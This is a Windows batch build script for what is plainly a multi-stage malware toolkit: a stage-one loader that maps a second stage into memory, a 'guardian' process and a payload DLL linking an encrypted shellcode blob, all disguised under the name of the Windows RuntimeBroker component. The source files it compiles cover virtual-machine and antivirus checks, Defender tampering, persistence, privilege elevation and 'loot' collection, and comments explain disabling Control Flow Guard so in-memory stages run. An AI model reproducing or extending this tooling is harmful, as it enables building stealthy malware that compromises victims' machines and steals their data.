@echo off
setlocal enabledelayedexpansion

REM Two-stage chain build: stage1.bin, stage2.bin, guardian EXE, payload DLL.
REM Canonical compiler flags: /W4 /permissive- /O2 /MT, strict warnings clean.

set PROJECT_NAME=RuntimeBroker
set ROOT_DIR=%~dp0
set SRC_DIR=%ROOT_DIR%src\
set BUILD_DIR=%ROOT_DIR%build
set OUT_DIR=%ROOT_DIR%out

if not exist "%BUILD_DIR%" mkdir "%BUILD_DIR%"
if not exist "%OUT_DIR%" mkdir "%OUT_DIR%"

echo [+] Generating build resources...
powershell -NoProfile -ExecutionPolicy Bypass -File "%ROOT_DIR%tools\gen_build_resources.ps1" -RcOutput "%BUILD_DIR%\version_generated.rc" -ManifestOutput "%BUILD_DIR%\runtimebroker.manifest"
if errorlevel 1 (
    echo [!] Build resource generation failed
    exit /b 1
)

set COMMON_SOURCES=encoded_strings.cpp gate.cpp vm_check.cpp av_check.cpp process.cpp session.cpp defender.cpp network.cpp pe_check.cpp persistence.cpp elevate.cpp pe_map.cpp

REM NOTE: /guard:cf is deliberately absent everywhere below. Stage 1 maps
REM stage 2 into its own process and runs it from memory; a CFG-instrumented
REM process validates every indirect call target against a bitmap the loader
REM builds only for images it maps, so the first guarded call into the mapped
REM stage fast-fails the process (0xC0000409) before stage 2 runs. The loader
REM stage gains nothing from CFG; see pe_map.cpp and cfg_thunk.cpp.
echo [+] Compiling common sources...
for %%S in (%COMMON_SOURCES%) do (
    echo     common\%%S
    cl /nologo /W4 /permissive- /O2 /GL /MT /GS /Gy /Zc:inline /Zc:strictStrings /Zc:throwingNew /D "_CRT_SECURE_NO_WARNINGS" /D "_WINSOCK_DEPRECATED_NO_WARNINGS" /D "NOMINMAX" /D "_WIN32_WINNT=0x0A00" /D "WIN32_LEAN_AND_MEAN" /I "%SRC_DIR%common" /c "%SRC_DIR%common\%%S" /Fo:"%BUILD_DIR%\common_%%~nS.obj"
    if errorlevel 1 (
        echo [!] Compilation failed: common\%%S
        exit /b 1
    )
)

REM CFG-free thunks. Deliberately built without /GL and without /guard:cf:
REM cross-image indirect calls into a manually mapped stage must not be
REM guard-instrumented, or ntdll fast-fails the process. See cfg_thunk.cpp.
echo [+] Compiling CFG-free thunks...
cl /nologo /W4 /permissive- /O2 /MT /GS /Gy /Zc:inline /Zc:strictStrings /Zc:throwingNew /D "_CRT_SECURE_NO_WARNINGS" /D "_WINSOCK_DEPRECATED_NO_WARNINGS" /D "NOMINMAX" /D "_WIN32_WINNT=0x0A00" /D "WIN32_LEAN_AND_MEAN" /I "%SRC_DIR%common" /c "%SRC_DIR%common\cfg_thunk.cpp" /Fo:"%BUILD_DIR%\common_cfg_thunk.obj"
if errorlevel 1 (
    echo [!] Compilation failed: common\cfg_thunk.cpp
    exit /b 1
)

set COMMON_OBJECTS=
for %%S in (%COMMON_SOURCES%) do set COMMON_OBJECTS=!COMMON_OBJECTS! "%BUILD_DIR%\common_%%~nS.obj"
set COMMON_OBJECTS=!COMMON_OBJECTS! "%BUILD_DIR%\common_cfg_thunk.obj"

REM ---------------------------------------------------------------------------
REM Stage 1 EXE
REM ---------------------------------------------------------------------------
echo [+] Compiling stage1...
cl /nologo /W4 /permissive- /O2 /GL /MT /GS /Gy /Zc:inline /Zc:strictStrings /Zc:throwingNew /D "_CRT_SECURE_NO_WARNINGS" /D "_WINSOCK_DEPRECATED_NO_WARNINGS" /D "NOMINMAX" /D "_WIN32_WINNT=0x0A00" /D "WIN32_LEAN_AND_MEAN" /I "%SRC_DIR%common" /I "%SRC_DIR%stage1" /c "%SRC_DIR%stage1\stage1_main.cpp" /Fo:"%BUILD_DIR%\stage1_main.obj"
if errorlevel 1 (
    echo [!] Compilation failed: stage1_main.cpp
    exit /b 1
)

echo [+] Linking stage1...
link /nologo /BREPRO /LTCG /SUBSYSTEM:WINDOWS,6.00 /ENTRY:wWinMainCRTStartup /DYNAMICBASE /NXCOMPAT /INCREMENTAL:NO /OPT:REF /OPT:ICF /OUT:"%OUT_DIR%\stage1.exe" "%BUILD_DIR%\stage1_main.obj" %COMMON_OBJECTS% "%BUILD_DIR%\%PROJECT_NAME%.res" winhttp.lib advapi32.lib shell32.lib ole32.lib oleaut32.lib taskschd.lib version.lib shlwapi.lib kernel32.lib crypt32.lib
if errorlevel 1 (
    echo [!] stage1 linking failed
    exit /b 1
)

REM ---------------------------------------------------------------------------
REM Stage 2 image (mapped in memory by stage 1 — never loaded by Windows).
REM
REM No /guard:cf here either: stage 2 is mapped into stage 1's process and a
REM CFG-instrumented host fast-fails on the first guarded indirect call into
REM mapped memory. See the note at the top of the build and cfg_thunk.cpp.
REM ---------------------------------------------------------------------------
echo [+] Compiling stage2...
cl /nologo /W4 /permissive- /O2 /GL /MT /GS /Gy /Zc:inline /Zc:strictStrings /Zc:throwingNew /D "_CRT_SECURE_NO_WARNINGS" /D "_WINSOCK_DEPRECATED_NO_WARNINGS" /D "NOMINMAX" /D "_WIN32_WINNT=0x0A00" /D "WIN32_LEAN_AND_MEAN" /I "%SRC_DIR%common" /I "%SRC_DIR%stage2" /c "%SRC_DIR%stage2\stage2_main.cpp" /Fo:"%BUILD_DIR%\stage2_main.obj"
if errorlevel 1 (
    echo [!] Compilation failed: stage2_main.cpp
    exit /b 1
)
cl /nologo /W4 /permissive- /O2 /GL /EHsc /MT /GS /Gy /Zc:inline /Zc:strictStrings /Zc:throwingNew /D "_CRT_SECURE_NO_WARNINGS" /D "_WINSOCK_DEPRECATED_NO_WARNINGS" /D "NOMINMAX" /D "_WIN32_WINNT=0x0A00" /D "WIN32_LEAN_AND_MEAN" /I "%SRC_DIR%common" /I "%SRC_DIR%stage2" /c "%SRC_DIR%stage2\loot.cpp" /Fo:"%BUILD_DIR%\stage2_loot.obj"
if errorlevel 1 (
    echo [!] Compilation failed: stage2\loot.cpp
    exit /b 1
)

echo [+] Linking stage2...
link /nologo /BREPRO /LTCG /SUBSYSTEM:WINDOWS,6.00 /ENTRY:wWinMainCRTStartup /DYNAMICBASE /NXCOMPAT /INCREMENTAL:NO /OPT:REF /OPT:ICF /OUT:"%OUT_DIR%\stage2.exe" "%BUILD_DIR%\stage2_main.obj" "%BUILD_DIR%\stage2_loot.obj" %COMMON_OBJECTS% "%BUILD_DIR%\%PROJECT_NAME%.res" winhttp.lib advapi32.lib shell32.lib ole32.lib oleaut32.lib taskschd.lib version.lib shlwapi.lib kernel32.lib bcrypt.lib
if errorlevel 1 (
    echo [!] stage2 linking failed
    exit /b 1
)

REM ---------------------------------------------------------------------------
REM Guardian EXE (RuntimeBrokerHost.exe)
REM ---------------------------------------------------------------------------
echo [+] Compiling guardian...
cl /nologo /W4 /permissive- /O2 /GL /guard:cf /MT /GS /Gy /Zc:inline /Zc:strictStrings /Zc:throwingNew /D "_CRT_SECURE_NO_WARNINGS" /D "_WINSOCK_DEPRECATED_NO_WARNINGS" /D "NOMINMAX" /D "_WIN32_WINNT=0x0A00" /D "WIN32_LEAN_AND_MEAN" /I "%SRC_DIR%common" /I "%SRC_DIR%guardian" /c "%SRC_DIR%guardian\guardian_main.cpp" /Fo:"%BUILD_DIR%\guardian_main.obj"
if errorlevel 1 (
    echo [!] Compilation failed: guardian_main.cpp
    exit /b 1
)

echo [+] Linking guardian...
link /nologo /BREPRO /LTCG /GUARD:CF /SUBSYSTEM:WINDOWS,6.00 /ENTRY:wWinMainCRTStartup /DYNAMICBASE /NXCOMPAT /INCREMENTAL:NO /OPT:REF /OPT:ICF /OUT:"%OUT_DIR%\RuntimeBrokerHost.exe" "%BUILD_DIR%\guardian_main.obj" %COMMON_OBJECTS% "%BUILD_DIR%\%PROJECT_NAME%.res" winhttp.lib advapi32.lib shell32.lib ole32.lib oleaut32.lib taskschd.lib version.lib shlwapi.lib kernel32.lib
if errorlevel 1 (
    echo [!] guardian linking failed
    exit /b 1
)

REM ---------------------------------------------------------------------------
REM Payload DLL (RuntimeBrokerHost.dll) — links the shellcode blob objects.
REM ---------------------------------------------------------------------------
echo [+] Compiling payload DLL...
cl /nologo /W4 /permissive- /O2 /MT /LD /GS /Gy /Zc:inline /Zc:strictStrings /D "_CRT_SECURE_NO_WARNINGS" /D "_WINSOCK_DEPRECATED_NO_WARNINGS" /D "NOMINMAX" /D "_WIN32_WINNT=0x0A00" /D "WIN32_LEAN_AND_MEAN" /I "%SRC_DIR%common" /I "%SRC_DIR%payload" /I "%SRC_DIR%payload\generated" /c "%SRC_DIR%payload\payload_main.cpp" /Fo:"%BUILD_DIR%\payload_main.obj"
if errorlevel 1 (
    echo [!] Compilation failed: payload_main.cpp
    exit /b 1
)

echo [+] Linking payload DLL...
link /nologo /BREPRO /LTCG /DLL /SUBSYSTEM:WINDOWS,6.00 /DYNAMICBASE /NXCOMPAT /INCREMENTAL:NO /OPT:REF /OPT:ICF /DEF:"%SRC_DIR%payload\generated\payload.def" /OUT:"%OUT_DIR%\RuntimeBrokerHost.dll" "%BUILD_DIR%\payload_main.obj" "%SRC_DIR%payload\generated\shellcode_blob.obj" "%SRC_DIR%payload\generated\shellcode_key.obj" "%SRC_DIR%payload\generated\shellcode_size.obj" kernel32.lib
if errorlevel 1 (
    echo [!] payload DLL linking failed
    exit /b 1
)

REM ---------------------------------------------------------------------------
REM Stage bins (shellcode conversion)
REM ---------------------------------------------------------------------------
echo [+] Converting stage EXEs to .bin...
python "%ROOT_DIR%tools\pe_to_bin.py" --in "%OUT_DIR%\stage1.exe" --out "%OUT_DIR%\stage1.bin" --magic
if errorlevel 1 (
    echo [!] stage1.bin conversion failed
    exit /b 1
)
python "%ROOT_DIR%tools\pe_to_bin.py" --in "%OUT_DIR%\stage2.exe" --out "%OUT_DIR%\stage2.bin" --magic
if errorlevel 1 (
    echo [!] stage2.bin conversion failed
    exit /b 1
)

echo.
echo [+] Build successful!
echo [+] stage1:      %OUT_DIR%\stage1.bin
echo [+] stage2:      %OUT_DIR%\stage2.bin
echo [+] guardian:    %OUT_DIR%\RuntimeBrokerHost.exe
echo [+] payload DLL: %OUT_DIR%\RuntimeBrokerHost.dll
echo.

for %%F in ("%OUT_DIR%\stage1.bin" "%OUT_DIR%\stage2.bin" "%OUT_DIR%\RuntimeBrokerHost.exe" "%OUT_DIR%\RuntimeBrokerHost.dll") do (
    echo     %%~nxF: %%~zF bytes
)
